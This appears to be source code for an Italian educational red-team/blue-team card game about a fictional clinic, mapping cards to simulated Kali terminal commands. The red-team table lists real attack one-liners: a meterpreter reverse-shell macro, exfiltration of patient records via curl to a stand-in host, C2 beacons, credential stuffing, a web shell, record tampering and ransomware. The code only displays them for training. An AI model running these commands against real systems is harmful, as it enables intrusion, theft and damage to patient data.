import { BLUE_CARDS, RED_CARDS, VULNS_BY_SIM_ID } from '../engine/data';
import { AREAS, GameAction, GameState, PlayerSide } from '../engine/types';
import { BLUE_SIM } from './kali/blue';
import { RED_SIM } from './kali/red';
import { creaCtx, L, SimLine } from './kali/sim';
import { Schermo, schermoBlue, schermoRed, schermoSoc } from './kali/schermi';
import { bloccoVistoDalRed, socView } from './kali/soc';

export type TerminalLineTone = 'plain' | 'ok' | 'warn' | 'err' | 'info' | 'dim';

export interface TerminalLine {
  text: string;
  tone?: TerminalLineTone;
  /** Pausa in ms prima che la riga compaia (tempo realistico del tool). */
  ms?: number;
  /** Spiegazione didattica della riga. */
  nota?: string;
}

export interface TerminalEntry {
  id: number;
  side: PlayerSide;
  visibleTo: PlayerSide | 'both';
  round: number;
  cardId?: string;
  command: string;
  output: TerminalLine[];
  /** Come leggere questo output: spiegazione generale del comando. */
  spiega?: string;
  /** Schermata simulata dell'app usata (browser, posta, SIEM...). */
  schermo?: Schermo | null;
}

/** Realistic Kali Linux offensive commands for all 55 Red Team cards (K1-K7) */
export const RED_CARD_COMMANDS: Record<string, string> = {
  // K1 — Reconnaissance
  'K1-01': 'googler --noprompt \'site:santavenera.lab filetype:pdf OR intitle:"index of"\'',
  'K1-02': 'theHarvester -d santavenera.lab -b all',
  'K1-03': 'sherlock --timeout 5 santavenera_staff && exiftool ./osint_photos/*.jpg',
  'K1-04': 'shodan search \'hostname:santavenera.lab OR org:"Clinica Santa Venera"\'',
  'K1-05': 'h8mail -t @santavenera.lab -c hibp_config.ini',
  'K1-06': 'curl -s "https://urlscan.io/api/v1/search/?q=domain:santavenera.lab" | jq .results[0]',
  'K1-07': 'xforce-cli --lookup santavenera.lab --enrich-cve',
  'K1-08': 'whois santavenera.lab && dig santavenera.lab ANY +short',
  'K1-09': 'nmap -sS -sV -p- vpn.santavenera.lab',
  'K1-10': 'dirb https://www.santavenera.lab /usr/share/wordlists/dirb/common.txt',
  'K1-11': 'wpscan --url https://www.santavenera.lab --enumerate vp,u',
  'K1-12': 'nikto -h https://referti.santavenera.lab',
  'K1-13': 'gvm-cli --gmp-username admin socket --xml "<start_task target=santavenera.lab/>"',
  'K1-14': 'recon-notes --physical --site "Clinica Santa Venera" --log-badges',
  'K1-15': 'voip-cli --call helpdesk@santavenera.lab --pretext survey',

  // K2 — Weaponization
  'K2-01': 'msfvenom -p windows/meterpreter/reverse_https LHOST=10.8.0.4 LPORT=443 -f vba -o referto_macro.docm',
  'K2-02': 'evilginx2 -p ./phishlets/santavenera-login.yaml -d santavenera-portal.org',
  'K2-03': 'rubberducky-encode -i payload_ehr.txt -o /media/usb/inject.bin',
  'K2-04': 'searchsploit -m exploits/linux/remote/vpn_rce_cve.py',
  'K2-05': 'grep "@santavenera.lab" /opt/breaches/combolist_2026.txt > creds_sv.txt',
  'K2-06': 'voiceclone-cli --sample director_clip.wav --script ./pretext_helpdesk.txt',

  // K3 — Delivery
  'K3-01': 'gophish-cli campaign launch --list all_staff.csv --template urgenza_hr.html',
  'K3-02': 'swaks --to primario@santavenera.lab --attach referto_macro.docm --server mail.santavenera.lab',
  'K3-03': 'curl -X POST -F "file=@referto_infetto.pdf" https://referti.santavenera.lab/upload',
  'K3-04': 'ops-log --drop-usb --zone "Sala Attesa" --label "Turni_Reparto_2026"',
  'K3-05': 'asterisk-cli -rx "originate SIP/helpdesk_sv extension pretext_reset"',
  'K3-06': 'proxmark3 -c "lf hid clone -r 2004a1b2c3" # badge clone corsia',
  'K3-07': 'sip-call --spoof direttore@santavenera.lab --audio ./deepfake_urgent.wav',

  // K4 — Exploitation
  'K4-01': 'msfconsole -q -x "use exploit/multi/handler; set LPORT 443; run"',
  'K4-02': 'msfconsole -q -x "use exploit/vpn/ssl_rce; set RHOSTS vpn.santavenera.lab; exploit"',
  'K4-03': 'python3 wp_plugin_rce.py --url https://www.santavenera.lab --cmd "id"',
  'K4-04': 'sqlmap -u "https://referti.santavenera.lab/view?id=1" --batch --dbs',
  'K4-05': 'hydra -C creds_sv.txt https-post-form "portal.santavenera.lab:/login:u=^USER^&p=^PASS^:F=err"',
  'K4-06': 'medusa -h iot-gw.santavenera.lab -u admin -p admin -M ssh',
  'K4-07': 'xfreerdp /v:rdp.santavenera.lab /u:operatore /p:Clinica2024!',
  'K4-08': 'ssh -i vendor_key.pem maint@gw-fornitore.santavenera.lab',
  'K4-09': 'powershell.exe -ep bypass -f \\\\10.8.0.4\\share\\dump_session.ps1',
  'K4-10': 'autorun-trigger --dev /dev/sdb1 --exec stage2_loader.exe',

  // K5 — Installation
  'K5-01': 'curl -s "https://www.santavenera.lab/uploads/.cache.php?c=whoami"',
  'K5-02': 'schtasks /create /tn "SvHealthSync" /tr "C:\\ProgramData\\svchost_upd.exe" /sc onlogon',
  'K5-03': 'linpeas.sh -a && sudo -l # privilege escalation -> SYSTEM/root',
  'K5-04': 'crackmapexec smb 10.10.20.0/24 -u admin -H $NTLM_HASH --exec-method wmiexec',
  'K5-05': 'wmic /node:ehr-db.santavenera.lab process call create "powershell -enc JAB..."',

  // K6 — Command & Control
  'K6-01': 'sliver-client --mtls c2.red-ops.net --beacon https://ehr.santavenera.lab --jitter 30s',
  'K6-02': 'dnscat2 --dns server=ns1.red-ops.net,domain=cdn-sv.net --secret=sv2026',
  'K6-03': 'mirai-c2 --botnet iot_sv_cams --scan-telnet --enroll-nodes 42',

  // K7 — Actions on Objectives
  'K7-01': 'psql -h ehr-db.santavenera.lab -U ehr_ro -c "SELECT * FROM cartelle_cliniche LIMIT 50;"',
  'K7-02': 'pg_dump -h ehr-db.santavenera.lab cartelle_cliniche | gzip | curl -T - https://drop.red-ops.net/dump.gz',
  'K7-03': 'wget -q https://www.santavenera.lab/backup/ehr_dump_2026.sql.gz',
  'K7-04': 'psql -h ehr-db.santavenera.lab -c "UPDATE cartelle_cliniche SET terapia=\'ERR\' WHERE active=true;"',
  'K7-05': 'sv-crypt --encrypt --target /mnt/ehr_storage --ext .locked --note RANSOM_NOTE.txt',
  'K7-06': 'hping3 --flood -S -p 443 prenotazioni.santavenera.lab',
  'K7-07': 'leak-site-cli --publish --org "Clinica Santa Venera" --countdown 48h',
  'K7-08': 'hugo-deploy --domain santavenera-news.org --post ./falso_comunicato.md',
  'K7-09': 'social-hijack --account @ClinicaSantaVenera --post ./disinfo_banner.txt',
};

/** Realistic Kali / Linux SOC defensive commands for all 36 Blue Team cards (BP/BD/BR) */
export const BLUE_CARD_COMMANDS: Record<string, string> = {
  // Prevention (BP)
  'BP-01': 'apt-get update && patch-ctl apply --critical --verify-cve',
  'BP-02': 'ansible-playbook hardening_sv.yml --tags "disable-default-creds,close-dir-index"',
  'BP-03': 'mfa-ctl enforce --scope vpn,ehr,social --fido2 --revoke-stale-tokens',
  'BP-04': 'modsecurity-ctl --mode Block --ruleset OWASP-CRS-4 --target www,referti',
  'BP-05': 'nft -f /etc/nftables/sv_segmentation.conf # isolate VLAN-MED & VLAN-IOT',
  'BP-06': 'rspamd-ctl --enable-sandbox --quarantine-macros --strict-dmarc',
  'BP-07': 'soc-awareness --launch-sim phishing_q2 --enroll-all-staff',
  'BP-08': 'helpdesk-policy --enforce-callback --out-of-band-verify --close V-PERS-2',
  'BP-09': 'usbguard set-default-policy block && badge-ctl audit-doors --close V-FIS-2',
  'BP-10': 'vendor-gw --enforce-ztna --revoke-shared-vpn --close V-FORN-1,V-FORN-2',
  'BP-11': 'pam-ctl --least-privilege --jit-elevation --block-lateral-k5-k7',
  'BP-12': 'pgcrypto-ctl --enable-tde --encrypt-table cartelle_cliniche --kms-hsm',
  'BP-13': 'borg create --immutable /mnt/offline-vault::ehr-{now} /var/lib/ehr',
  'BP-14': 'clinic-comms --broadcast-prebunking "Nessuna richiesta dati via SMS/email"',

  // Detection (BD)
  'BD-01': 'wazuh-ctl status && siem-correlate --enable-soc-boost +1',
  'BD-02': 'suricata -c /etc/suricata/suricata.yaml -i eth0 --detect-scans',
  'BD-03': 'goaccess /var/log/nginx/access.log --alert-on "dirb|nikto|wpscan"',
  'BD-04': 'edr-agent --realtime-monitor --block-injection --telemetry full',
  'BD-05': 'dlp-ehr --watch-queries --alert-bulk-export --threshold 10rows/min',
  'BD-06': 'dnstwist --registered santavenera.lab && social-watch --brand SantaVenera',
  'BD-07': 'cctv-soc --link-badge-logs --enable-physical-boost +1',
  'BD-08': 'soc-hotline --enable-internal-report --boost +1',
  'BD-09': 'xforce-feed --pull-iocs --inspect-threat-queue --reorder',
  'BD-10': 'hibp-domain-check --domain santavenera.lab --force-pw-reset-if-pwned',
  'BD-11': 'openvas-cli --internal-va --scan-surface santavenera.lab',
  'BD-12': 'pentest-audit --scope all --enumerate-vulns --intel-adversary',
  'BD-13': 'honeypot-ehr --deploy-decoy-record "Paziente_Civetta_00" --trap-k7',

  // Response (BR)
  'BR-01': 'ir-playbook --activate-dual-defense --combine-primaries',
  'BR-02': 'edr-agent isolate-host --drop-network --purge-k4',
  'BR-03': 'velociraptor hunt --artifact Linux.Detection.Chain --eradicate',
  'BR-04': 'keycloak-cli --rotate-all-secrets --revoke-i-cred --kill-sessions',
  'BR-05': 'borg extract /mnt/offline-vault::ehr-latest --restore-ehr --clear-ransomware',
  'BR-06': 'gdpr-cli --notify-garante --art33 --within-72h --seal-report',
  'BR-07': 'clinic-comms --verified-advisory --restore-patient-trust',
  'BR-08': 'registrar-abuse --takedown-lookalike santavenera-portal.org --sinkhole-dns',
  'BR-09': 'social-sec --lock-official-account --publish-official-denial',
};

function vulnLabel(simId: string | null | undefined): string {
  if (!simId) return 'UNKNOWN';
  if (simId === 'SAFE') return 'SAFE (nessuna vulnerabilità)';
  const v = VULNS_BY_SIM_ID[simId];
  return v ? `${v.id} (${v.name})` : simId;
}

const asLines = (l: SimLine[]): TerminalLine[] => l;

/** Comando e output reali che il SOC vede quando arriva un attacco. */
function socEntry(
  redId: string,
  prev: GameState,
  next: GameState,
  nextId: () => number,
  extra: TerminalLine[] = []
): TerminalEntry | null {
  const v = socView(redId);
  if (!v) return null;
  const ctx = creaCtx(prev, next, `soc-${redId}`);
  const schermo = schermoSoc(redId, ctx);
  return {
    id: nextId(),
    side: 'Blue',
    visibleTo: 'Blue',
    round: prev.round,
    cardId: redId,
    command: v.cmd,
    output: [...asLines(v.righe(ctx)), ...extra],
    spiega: v.spiega,
    schermo,
  };
}

/**
 * Genera comando + output realistici confrontando lo stato PRIMA (`prev`) e DOPO (`next`)
 * di un'azione. Il Red vede i suoi tool, il Blue vede le tracce nei log della clinica.
 */
export function buildTerminalEntries(
  prev: GameState,
  action: GameAction,
  next: GameState,
  nextId: () => number
): TerminalEntry[] {
  const entries: TerminalEntry[] = [];
  const round = prev.round;

  // 1. RED: RICOGNIZIONE K1
  if (action.type === 'RED_USA_K1') {
    const c = RED_CARDS[action.cardId];
    if (!c) return entries;
    const baseCmd = RED_CARD_COMMANDS[c.id] || c.command || `recon-tool ${c.id.toLowerCase()} santavenera.lab`;
    const targetSuffix = action.targetAreas?.length ? ` # aree: ${action.targetAreas.join(',')}` : '';
    const ctx = creaCtx(prev, next, c.id, { bersagli: action.targetAreas ?? [] });
    const sim = RED_SIM[c.id];

    let out: TerminalLine[];
    if (c.webtool && ctx.waf) {
      out = [
        L('[-] HTTP/1.1 403 Forbidden', 'err', 500, 'Il WAF della clinica riconosce lo scanner dal suo comportamento e dal User-Agent e lo blocca.'),
        L('[-] ModSecurity: Access denied with code 403 (phase 2). Matched "scanner detection" rule 913100', 'err', 100),
        L('[!] Nessun dato raccolto sul perimetro web', 'warn', 200),
      ];
    } else {
      out = sim ? asLines(sim.run(ctx)) : [L(`[*] Scan completed on santavenera.lab`, 'info')];
    }

    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId: c.id,
      command: `${baseCmd}${targetSuffix}`,
      output: out,
      spiega: sim?.spiega,
      schermo: c.webtool && ctx.waf ? null : schermoRed(c.id, 'run', ctx),
    });

    // Il Blue vede le tracce solo se la scansione è rumorosa (cubetto) o bloccata dal WAF.
    const newCubes = AREAS.filter((a) => !prev.superficie[a].cubettoRosso && next.superficie[a].cubettoRosso);
    if (c.webtool && ctx.waf) {
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'Blue',
        round,
        cardId: 'BP-04',
        command: 'tail -n 2 /var/log/modsecurity/audit.log',
        output: [
          L(`[client 203.0.113.47] ModSecurity: Access denied with code 403. Matched rule 913100 "Found User-Agent associated with security scanner" [hostname "www.santavenera.lab"]`, 'warn', 300),
          L('[+] Richiesta scartata: lo scanner non ha raccolto informazioni', 'ok', 200),
        ],
        spiega: 'Il WAF ha riconosciuto lo scanner del Red e ha risposto 403. Il SOC vede il tentativo nel log di audit.',
      });
    } else if (c.active && newCubes.length > 0) {
      const e = socEntry(c.id, prev, next, nextId, [
        L(`[*] Area segnata come osservata: ${newCubes.join(', ')}`, 'info', 200),
      ]);
      if (e) entries.push(e);
    }
    return entries;
  }

  // 2. RED GIOCA UNA CARTA (K2-K7)
  if (action.type === 'RED_GIOCA_CARTA') {
    const cid = prev.red.mano[action.handIndex];
    const c = cid ? RED_CARDS[cid] : null;
    if (!c) return entries;

    const cmd = RED_CARD_COMMANDS[c.id] || `exploit-exec --module ${c.id.toLowerCase()} santavenera.lab`;
    const sim = RED_SIM[c.id];
    const ctx = creaCtx(prev, next, c.id);
    const isAttack = next.fase === 'RISPOSTA_BLUE' && next.attaccoInCorso;

    if (isAttack && next.attaccoInCorso) {
      entries.push({
        id: nextId(),
        side: 'Red',
        visibleTo: 'Red',
        round,
        cardId: c.id,
        command: cmd,
        output: [
          ...(sim ? asLines(sim.run(ctx)) : []),
          L(`[*] Forza attacco ${next.attaccoInCorso.punteggio} · tracce lasciate: ${next.attaccoInCorso.tracce.join(', ')}`, 'dim', 200,
            'Le tracce sono i segni che l\'attacco lascia nei sistemi: le difese del Blue che controllano quelle tracce possono fermarlo.'),
          L('[*] In attesa della risposta del bersaglio...', 'dim', 200),
        ],
        spiega: sim?.spiega,
        schermo: schermoRed(c.id, 'run', ctx),
      });

      const soc = socEntry(c.id, prev, next, nextId, [
        L(`[!] ALLARME: attività ostile in corso (forza ${next.attaccoInCorso.punteggio}). Tracce: ${next.attaccoInCorso.tracce.join(', ')}`, 'err', 300,
          'Per bloccare, il Blue deve rispondere con difese che controllano almeno una di queste tracce e con forza sufficiente.'),
      ]);
      if (soc) entries.push(soc);
    } else {
      // Preparazione (es. K2): avviene sul computer del Red, il Blue non vede nulla.
      entries.push({
        id: nextId(),
        side: 'Red',
        visibleTo: 'Red',
        round,
        cardId: c.id,
        command: cmd,
        output: [
          ...(sim ? asLines(sim.run(ctx)) : [L(`[+] Modulo ${c.id} (${c.name}) pronto`, 'ok')]),
          ...(c.unlocks.length > 0
            ? [L(`[*] Prossimi passi sbloccati: ${c.unlocks.join(', ')}`, 'info', 200)]
            : []),
          ...(sim && ctx.tracce.length === 0 && c.phase === 2
            ? [L('[*] Nessuna traccia lasciata: tutto è avvenuto sulla macchina del Red', 'dim', 150,
                'L\'armamento non tocca i sistemi della clinica, per questo il SOC non può vederlo.')]
            : []),
        ],
        spiega: sim?.spiega,
        schermo: schermoRed(c.id, 'run', ctx),
      });
    }
    return entries;
  }

  // 3. BLUE GIOCA UNA CARTA (slot o istantanea)
  if (action.type === 'BLUE_GIOCA_CARTA') {
    const cid = prev.blue.mano[action.handIndex];
    const b = cid ? BLUE_CARDS[cid] : null;
    if (!b) return entries;

    let cmd = BLUE_CARD_COMMANDS[b.id] || `soc-ctl apply --control ${b.id.toLowerCase()}`;
    if (action.targetArea) cmd += ` --area ${action.targetArea}`;
    if (action.targetAreas?.length) cmd += ` --areas ${action.targetAreas.join(',')}`;
    if (action.targetPile) cmd += ` --queue K${action.targetPile}`;
    if (action.targetPatientIds?.length) cmd += ` --patients ${action.targetPatientIds.length}`;

    const ctx = creaCtx(prev, next, b.id, {
      bersagli: action.targetAreas ?? (action.targetArea ? [action.targetArea] : []),
    });
    const sim = BLUE_SIM[b.id];
    const out: TerminalLine[] = sim ? [...asLines(sim.run(ctx))] : [L(`[+] Eseguito [${b.id}] ${b.name}`, 'ok')];

    if (b.play === 'slot') {
      out.push(L(`[*] Controllo attivo nello slot #${next.blue.slot.length} (coperto: il Red non sa quale sia)`, 'dim', 200));
      if (b.checklist.length > 0) {
        out.push(L(`[*] Tracce sorvegliate: ${b.checklist.join(', ')} · forza difesa: ${b.score ?? 'supporto +1'}`, 'info', 100,
          'Questa difesa può fermare gli attacchi che lasciano almeno una di queste tracce.'));
      }
    }
    if (prev.red.indizi.includes('I-CRED') && !next.red.indizi.includes('I-CRED')) {
      out.push(L('[+] Credenziali rubate dal Red (I-CRED) invalidate', 'ok', 200));
    }
    if (prev.notifichePendenti.length > next.notifichePendenti.length) {
      out.push(L('[+] Notifica GDPR depositata: sanzione evitata', 'ok', 200));
    }

    const isPrivate = b.play === 'slot' || b.va > 0 || b.ti || b.id === 'BD-12' || b.id === 'BD-10';
    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: isPrivate ? 'Blue' : 'both',
      round,
      cardId: b.id,
      command: cmd,
      output: out,
      spiega: sim?.spiega,
      schermo: schermoBlue(b.id, ctx),
    });
    return entries;
  }

  // 4/5. ESITO DELL'ATTACCO: il Blue risponde o lascia passare
  if ((action.type === 'BLUE_RISPONDI' || action.type === 'BLUE_PASSA_RISPOSTA') && prev.attaccoInCorso) {
    const atk = prev.attaccoInCorso;
    const atkCard = RED_CARDS[atk.cardId];
    const sim = RED_SIM[atk.cardId];
    const blocked = action.type === 'BLUE_RISPONDI' && next.red.scarti.length > prev.red.scarti.length;

    const primaryIds =
      action.type === 'BLUE_RISPONDI'
        ? action.primaries
            .map((p) => (p.source === 'slot' ? prev.blue.slot.find((s) => s.uid === p.slotUid)?.id : prev.blue.mano[p.handIndex]))
            .filter((x): x is string => Boolean(x))
        : [];

    const ctx = creaCtx(prev, next, `esito-${atk.cardId}`, { difese: primaryIds });
    const deltaFatt = next.fatturato - prev.fatturato;

    // Blue
    const blueCmd =
      primaryIds.length > 0
        ? primaryIds.map((id) => BLUE_CARD_COMMANDS[id] || `soc-defend --card ${id}`).join(' && ')
        : 'journalctl -p crit -n 3 --no-pager';
    const blueOut: TerminalLine[] = [];
    if (blocked) {
      blueOut.push(L(`[+] ATTACCO BLOCCATO: ${atkCard?.name ?? atk.cardId} fermato da ${primaryIds.map((id) => BLUE_CARDS[id]?.name ?? id).join(' + ')}`, 'ok', 400,
        'La difesa controllava una delle tracce dell\'attacco e aveva forza sufficiente.'));
      if (prev.red.indizi.includes('I-CRED') && !next.red.indizi.includes('I-CRED')) blueOut.push(L('[+] Credenziali rubate revocate', 'ok', 150));
      if (prev.red.catena.length > next.red.catena.length) blueOut.push(L('[+] Host isolato: accesso dell\'attaccante rimosso', 'ok', 150));
    } else {
      blueOut.push(L(primaryIds.length ? `[-] Difesa insufficiente contro ${atkCard?.name ?? atk.cardId} (forza ${atk.punteggio})` : `[-] Nessuna difesa attivata contro ${atkCard?.name ?? atk.cardId}`, 'err', 400,
        primaryIds.length ? 'La difesa non copriva le tracce dell\'attacco o era troppo debole.' : 'Senza una difesa che sorveglia le tracce giuste, l\'attacco passa.'));
      if (deltaFatt < 0) blueOut.push(L(`[!] Impatto: ${deltaFatt} Fatturato (ora ${next.fatturato})`, 'err', 200));
      if (next.ransomwareAttivo && !prev.ransomwareAttivo) blueOut.push(L('[!] RANSOMWARE ATTIVO: -2 Fatturato a ogni round finché non si ripristina dal backup', 'err', 200));
      if (next.notifichePendenti.length > prev.notifichePendenti.length) blueOut.push(L('[!] Violazione di dati personali: notifica al Garante entro 72 ore (GDPR art. 33)', 'warn', 200,
        'Nel gioco hai un tempo limitato per giocare "Notifica al Garante" ed evitare la multa.'));
    }
    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: 'both',
      round,
      cardId: primaryIds[0] ?? atk.cardId,
      command: blueCmd,
      output: blueOut,
    });

    // Red
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'both',
      round,
      cardId: atk.cardId,
      command: `# esito: ${atkCard?.name ?? atk.cardId}`,
      output: blocked
        ? [...asLines(bloccoVistoDalRed(ctx)), L('[-] Carta scartata', 'warn', 200)]
        : [
            ...(sim?.ok ? asLines(sim.ok(ctx)) : [L(`[+] ${atkCard?.name ?? atk.cardId}: riuscito`, 'ok', 400)]),
            ...(deltaFatt < 0 ? [L(`[+] Danno alla clinica: ${deltaFatt} Fatturato`, 'ok', 200)] : []),
          ],
      schermo: blocked ? null : schermoRed(atk.cardId, 'ok', ctx),
    });
    return entries;
  }

  // 6. RED SCEGLIE I PAZIENTI (furto, lettura, alterazione)
  if (action.type === 'RED_SCEGLI_PAZIENTI') {
    const names = action.patientIds.map((pid) => prev.pazienti.find((p) => p.id === pid)?.shortName ?? pid);
    const leftCount = next.pazientiUsciti - prev.pazientiUsciti;
    const cardId = prev.bersaglioPendente?.cardId ?? 'K7-01';
    const sim = RED_SIM[cardId];
    const ctx = creaCtx(prev, next, `pazienti-${cardId}`, { pazienti: names });

    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId,
      command: RED_CARD_COMMANDS[cardId] ?? `ehr-exfil --records ${names.join(',')}`,
      output: [
        ...(sim?.dati ? asLines(sim.dati(ctx)) : [L(`[+] Cartelle compromesse: ${names.join(', ')}`, 'ok')]),
        ...(leftCount > 0 ? [L(`[+] ${leftCount} paziente/i hanno perso fiducia e lasciato la clinica`, 'warn', 200)] : []),
      ],
      spiega: 'Ogni riga è la cartella clinica di una persona: diagnosi, terapie, esami. Per questo i dati sanitari sono tra i più protetti dal GDPR.',
      schermo: schermoRed(cardId, 'dati', ctx),
    });

    const soc = socEntry(cardId, prev, next, nextId, [
      L(`[!] Cartelle coinvolte: ${names.join(', ')}`, 'err', 200),
      ...(leftCount > 0 ? [L(`[!] ${leftCount} paziente/i hanno lasciato la clinica`, 'warn', 200)] : []),
    ]);
    if (soc) entries.push(soc);
    return entries;
  }

  // 7. EVENTO: il Red guarda gratis un'area (bollettino CVE)
  if (action.type === 'EVENTO_SCEGLI_AREA') {
    const v = next.superficie[action.area].vulnId;
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      command: `cve-feed --advisory-2026 --match ${action.area}`,
      output: [L(`[+] Area ${action.area}: ${vulnLabel(v)}`, v === 'SAFE' ? 'dim' : 'ok', 500)],
      spiega: 'Quando esce un bollettino di sicurezza, gli attaccanti controllano subito chi è ancora vulnerabile.',
    });
    return entries;
  }

  return entries;
}
